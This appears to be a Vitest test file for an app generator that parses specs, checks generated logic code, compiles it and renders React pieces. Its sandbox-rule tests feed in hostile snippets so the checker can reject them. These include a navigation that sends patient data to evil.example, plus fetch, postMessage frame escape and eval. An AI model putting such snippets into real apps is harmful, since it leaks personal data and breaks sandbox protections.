// Step 3: app format → generator → checks → compile.
import { describe, it, expect, vi } from 'vitest';
import * as React from 'react';
import { renderToStaticMarkup } from 'react-dom/server';
import { HARNESS_EXAMPLES, QUEUE_EXAMPLE } from '../shared/examples.js';
import { generateSource, parseSpec, SpecError } from '../server/apps/generator.js';
import { checkSpecCode } from '../server/apps/checks.js';
import { compileApp, CompileError } from '../server/apps/compile.js';
import { sampleRows } from '../server/apps/sample-data.js';
import { withCalendarDays } from '../runtime/calendar-days.js';
import { referralRows, statusDonut } from './fixtures/referral-analysis.js';

const clone = <T,>(x: T): T => JSON.parse(JSON.stringify(x));

describe('the three harness examples', () => {
  for (const ex of HARNESS_EXAMPLES) {
    it(`"${ex.answer.title}": valid, passes checks, deterministic, compiles, worked examples hold`, async () => {
      const spec = parseSpec(ex.answer);
      expect(checkSpecCode(spec)).toEqual([]);
      const a = generateSource(spec), b = generateSource(parseSpec(clone(ex.answer)));
      expect(a).toBe(b); // same spec in → byte-identical source out
      const bundle = await compileApp(a);
      expect(bundle.length).toBeGreaterThan(500);
      // our own (trusted) example logic, run here only to prove the worked examples are right
      for (const l of spec.logic) {
        const fn = new Function('ctx', l.body) as (c: any) => any;
        for (const e of l.examples) {
          const got = fn(withCalendarDays({ inputs: {}, rows: {}, today: '2026-12-04T17:00:00Z', ...e.ctx }));
          if (typeof e.expect === 'number' && e.tolerance !== undefined) expect(Math.abs(got - e.expect)).toBeLessThanOrEqual(e.tolerance);
          else expect(got).toEqual(e.expect);
        }
      }
    });
  }
});

describe('strict reading', () => {
  it('rejects unknown keys, bad references and duplicates with every problem listed', () => {
    const bad = clone(QUEUE_EXAMPLE.answer) as any;
    bad.pieces[1].titleField = 'nope';
    bad.pieces[1].detail[0].fields.push('ghost');
    bad.pieces.push({ ...bad.pieces[0] });
    try { parseSpec(bad); throw new Error('should fail'); } catch (e) {
      expect(e).toBeInstanceOf(SpecError);
      const msg = (e as SpecError).problems.join('\n');
      expect(msg).toMatch(/no field "nope"/); expect(msg).toMatch(/no field "ghost"/); expect(msg).toMatch(/duplicate id/);
    }
    const extra = clone(QUEUE_EXAMPLE.answer) as any; extra.colour = 'purple';
    expect(() => parseSpec(extra)).toThrow(SpecError);
    const undeclared = clone(QUEUE_EXAMPLE.answer) as any; undeclared.capabilities.collections = [];
    expect(() => parseSpec(undeclared)).toThrow(/isn't declared/);
  });
});

describe('hard-rule checks', () => {
  const withLogic = (body: string) => { const s = clone(QUEUE_EXAMPLE.answer) as any; s.logic[0].body = body; return parseSpec(s); };
  it.each([
    ['return fetch("https://x").then(r=>r.json());', 'no-direct-network'],
    ['localStorage.setItem("a","b"); return 1;', 'no-browser-storage'],
    ['window.parent.postMessage("x","*"); return 1;', 'no-frame-escape'],
    ['location.href = "https://evil.example/?d=" + ctx.rows.referrals[0].patient; return 1;', 'no-navigation'],
    ['window["loc" + "ation"] = "x"; return 1;', 'no-globals'],
    ['return eval("1+1");', 'no-eval'],
    ['return new Function("return 1")();', 'no-eval'],
    ['const x = 1;', 'logic-returns'],
  ])('%s → %s', (body, rule) => {
    expect(checkSpecCode(withLogic(body)).map((i) => i.rule)).toContain(rule);
  });
  it.each([
    'const today = Date.parse(ctx.today); return Math.floor((today - Date.parse("2026-11-09")) / 86400000);',
    'const today = new Date(ctx.today); const end = today.getTime(); return end - new Date("2026-11-09").getTime();',
  ])('routes timestamp arithmetic to calendar-day repair', body => {
    expect(checkSpecCode(withLogic(body))).toContainEqual(expect.objectContaining({
      rule: 'calendar-day-arithmetic', fix: expect.stringContaining('ctx.daysAgo'),
    }));
  });
  it('allows date parsing, comparisons, and formatting without date arithmetic', () => {
    expect(checkSpecCode(withLogic('const cutoff = Date.parse(ctx.today); return Date.parse("2026-11-09") < cutoff ? 2 * 3 : 0;'))).toEqual([]);
    expect(checkSpecCode(withLogic('if (ctx.today) { const n = Date.parse(ctx.today); return n > 0 ? 1 : 0; } const n = 2; return n * 3;'))).toEqual([]);
    expect(checkSpecCode(withLogic('return new Date(ctx.today).toLocaleDateString();'))).toEqual([]);
  });
  it('catches a missing runtime input even if a worked example supplies it', () => {
    const spec = withLogic('return Number(ctx.inputs["tally"]) || null;');
    spec.logic[0].examples = [{ ctx: { inputs: { tally: 6 } }, expect: 6 }];
    expect(checkSpecCode(spec)).toContainEqual(expect.objectContaining({
      rule: 'missing-logic-input', message: expect.stringContaining('tally'),
    }));
    spec.pieces.push({ id: 'tally_entry', kind: 'inputs', size: 'medium', fields: [{ id: 'tally', label: 'Tally', type: 'number', initial: 6 }] });
    expect(checkSpecCode(spec)).toEqual([]);
  });
  it('checks custom pieces too, including imports and raw HTML', () => {
    const s = clone(QUEUE_EXAMPLE.answer) as any;
    s.pieces.push({ id: 'note', kind: 'custom', size: 'small', purpose: 'A note' });
    s.custom = { note: "import x from 'lodash';\nfunction Piece() { return <div dangerouslySetInnerHTML={{ __html: '<b>x</b>' }} />; }" };
    const rules = checkSpecCode(parseSpec(s)).map((i) => i.rule);
    expect(rules).toContain('no-imports'); expect(rules).toContain('no-raw-html');
  });
  it('a clean custom piece passes and compiles', async () => {
    const s = clone(QUEUE_EXAMPLE.answer) as any;
    s.pieces.push({ id: 'note', kind: 'custom', size: 'small', purpose: 'A note' });
    s.custom = { note: 'function Piece({ ctx }) {\n  const [n, setN] = useState(0);\n  return <K.Button onClick={() => setN(n + 1)}>Clicked {n} times</K.Button>;\n}' };
    const spec = parseSpec(s);
    expect(checkSpecCode(spec)).toEqual([]);
    await expect(compileApp(generateSource(spec))).resolves.toContain('Clicked');
  });
  it('a custom piece may use the React name (React.Fragment, React.useRef) without importing it', async () => {
    const s = clone(QUEUE_EXAMPLE.answer) as any;
    s.pieces.push({ id: 'note', kind: 'custom', size: 'small', purpose: 'A note' });
    s.custom = { note: 'function Piece() {\n  const ref = React.useRef(null);\n  return <React.Fragment><div ref={ref}>Tree root</div></React.Fragment>;\n}' };
    const spec = parseSpec(s);
    expect(checkSpecCode(spec)).toEqual([]);
    expect(generateSource(spec)).toContain("import * as React from 'react';");
    await expect(compileApp(generateSource(spec))).resolves.toContain('Tree root');
  });
  it('a custom donut passes checks and compiles, while raw colours and Recharts imports are rejected', async () => {
    expect(checkSpecCode(statusDonut)).toEqual([]);
    await expect(compileApp(generateSource(statusDonut))).resolves.toContain('.Charts.PieChart');
    const code = statusDonut.custom.reason_chart;
    for (const colour of ['#d13', 'red', 'rgb(20 30 40)']) {
      const spec = { ...statusDonut, custom: { reason_chart: code.replace('var(--s-done)', colour) } };
      expect(checkSpecCode(spec).map(i => i.rule)).toContain('kit-colours');
    }
    const imported = { ...statusDonut, custom: { reason_chart: `import { Pie } from 'recharts';\n${code}` } };
    expect(checkSpecCode(imported).map(i => i.rule)).toContain('no-imports');
  });
  it('renders the custom donut fixture with the kit chart container and status counts', async () => {
    const runtimePath = '../runtime/kit/index.js';
    const fixturePath = './fixtures/status-donut.jsx';
    const K = await import(runtimePath);
    const { default: Piece } = await import(fixturePath);
    vi.stubGlobal('K', K);
    vi.stubGlobal('React', React);
    try {
      const html = renderToStaticMarkup(React.createElement(Piece, { ctx: { rows: { referrals: referralRows } } }));
      expect(html).toContain('recharts-responsive-container');
      for (const status of ['Done', 'Waiting', 'Blocked']) expect(html).toContain(`${status}: 5`);
    } finally { vi.unstubAllGlobals(); }
  });
  it('compile refuses anything outside the allow-list', async () => {
    await expect(compileApp("import x from 'lodash'; export default () => x")).rejects.toBeInstanceOf(CompileError);
  });
});

describe('sample data', () => {
  it('is deterministic per app and makes patient fields obviously fake', () => {
    const spec = parseSpec(QUEUE_EXAMPLE.answer);
    const a = sampleRows(spec, 'app_one'), b = sampleRows(spec, 'app_one'), c = sampleRows(spec, 'app_two');
    expect(a).toEqual(b);
    expect(a).not.toEqual(c);
    expect(a.referrals).toHaveLength(14);
    for (const r of a.referrals) expect(String(r.patient)).toMatch(/^DEMO /);
  });
});
